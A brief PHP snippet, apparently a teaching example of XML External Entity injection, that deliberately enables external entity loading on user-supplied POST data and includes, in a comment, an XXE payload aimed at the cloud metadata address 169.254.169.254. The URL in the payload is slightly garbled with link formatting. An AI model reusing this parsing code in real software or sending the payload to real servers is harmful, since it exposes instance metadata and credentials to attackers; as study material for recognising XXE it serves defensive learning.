<?php
    libxml_disable_entity_loader(false);
    // XML payload tries to access internal service:
    // <!DOCTYPE foo [ <!ENTITY xxe SYSTEM "[http://169.254.169.254/latest/meta-data/](http://169.254.169.254/latest/meta-data/)"> ]><foo>&xxe;</foo>
    $xmlData = $_POST['data'];
    $doc = new DOMDocument();
    $doc->loadXML($xmlData, LIBXML_NOENT | LIBXML_DTDLOAD);
    $item = $doc->getElementsByTagName("item")->item(0);
    echo $item->nodeValue;
    ?>